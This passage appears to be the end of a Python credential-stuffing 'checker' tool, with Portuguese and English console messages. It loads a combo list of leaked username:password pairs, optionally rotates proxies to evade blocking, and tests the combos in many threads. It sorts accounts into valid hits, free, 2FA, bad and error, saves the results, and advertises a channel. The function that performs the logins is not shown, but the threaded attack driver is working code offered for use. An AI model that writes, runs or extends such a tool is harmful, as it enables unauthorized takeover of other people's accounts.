    print(out_c("[*] Selecione a combo list...", LGREEN))
    combo_path = select_db_file()
    if not combo_path:
        print(out_c("[x] Ação abortada pelo usuário.", RED))
        return
    print(out_c(f"[+] Combo alvo: {combo_path}", GREEN))

    tracker = ComboTracker(combo_path, UNCHECKED_FILE)
    combos = tracker.snapshot()
    if not combos:
        print(out_c("[!] Nenhuma combo carregada.", YEL))
        return

    use_proxy = ask("proxy? (y/n)", default="n").strip().lower()
    proxy_list = []

    if use_proxy in ("s", "sim", "y", "yes"):
        proxy_file = "proxy.txt"
        ensure_proxy_file(proxy_file)
        proxy_list = load_proxies(proxy_file)
        if proxy_list:
            print(out_c(f"[+] {len(proxy_list)} proxy loaded.", LGREEN))
        else:
            print(out_c("[!] err, no proxy found in proxy.txt", YEL))
    else:
        print(out_c("[!] Executando direto (sem proxy).", YEL))

    t_raw = ask("threads", default="10")
    try:
        threads_count = max(1, int(t_raw))
    except ValueError:
        threads_count = 10

    save_lock = threading.Lock()
    seen_keys = set()
    dedupe_lock = threading.Lock()
    max_retry_attempts = DEFAULT_CONFIG["retries"]["error_proxy_attempts"]

    print()
    print(out_c("  ┌──────────────────────────────────────────────┐", GREY))
    print(out_c("  │", GREY) + f"  combos  : {out_c(str(len(combos)), LGREEN):<34}" + out_c("│", GREY))
    print(out_c("  │", GREY) + f"  threads : {out_c(str(threads_count), LGREEN):<34}" + out_c("│", GREY))
    mode = "direto" if not proxy_list else f"{len(proxy_list)} proxy"
    print(out_c("  │", GREY) + f"  proxy   : {out_c(mode, LGREEN):<34}" + out_c("│", GREY))
    print(out_c("  │", GREY) + f"  channel : {out_c(CNN, CYAN):<34}" + out_c("│", GREY))
    print(out_c("  └──────────────────────────────────────────────┘", GREY))
    print()

    status_box = TopStatus(total=len(combos))
    status_box.draw_initial()

    start_time = datetime.now().timestamp()

    try:
        with ThreadPoolExecutor(max_workers=threads_count) as ex:
            futures = {
                ex.submit(
                    process_combo,
                    combo,
                    proxy_list,
                    save_lock,
                    seen_keys,
                    dedupe_lock,
                    max_retry_attempts,
                ): combo
                for combo in combos
            }
            for fut in as_completed(futures):
                combo, label, reason, data = fut.result()
                status_box.bump(label)
                tracker.remove(combo)

                if label == "VALID":
                    status_box.emit("  [VALID] " + format_hit_line(combo, data, "HIT"), LGREEN)
                elif label == "FREE":
                    status_box.emit("  [FREE] " + format_hit_line(combo, data, "FREE"), CYAN)
                elif label == "2FA":
                    status_box.emit("  [2FA] " + format_hit_line(combo, data, "2FA"), MAG)
                elif label == "BAD":
                    status_box.emit(f"  [BAD] {combo} ({reason or 'invalid'})", RED)
                    with save_lock:
                        try:
                            with open(INVALID_FILE, "a", encoding="utf-8") as f:
                                f.write(combo + "\n")
                        except Exception:
                            pass
                else:
                    status_box.emit(f"  [ERR] {combo} ({reason or 'error'})", YEL)
                    with save_lock:
                        try:
                            with open(ERR_FILE, "a", encoding="utf-8") as f:
                                f.write(f"{combo}\t{reason or 'error'}\n")
                        except Exception:
                            pass
    finally:
        tracker.flush()

    elapsed = datetime.now().timestamp() - start_time
    remaining = len(tracker.snapshot())

    print("\n")
    print(out_c("  ╔══════════════════════════════════════════════╗", GREEN))

    def boxline(text, color=LGREEN, w=46):
        print(out_c("  ║", GREEN) + out_c(text.center(w), color) + out_c("║", GREEN))

    boxline(f"   DONE  ·  {elapsed:.1f}s")
    boxline(
        f"   valid {status_box.valid}  ·  free {status_box.free}  ·  2fa {status_box.twofa}  ·  bad {status_box.bad}  ·  err {status_box.err}",
        GREY,
    )
    boxline(f"   remaining {remaining}  ·  saved to: {RESULTS_DIR}/", GREY)
    boxline(f"   Channel: {CNN}", CYAN)
    print(out_c("  ╚══════════════════════════════════════════════╝", GREEN))
    print()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(out_c(f"\n\n  stopped by user. progress preserved in {UNCHECKED_FILE}.\n", YEL))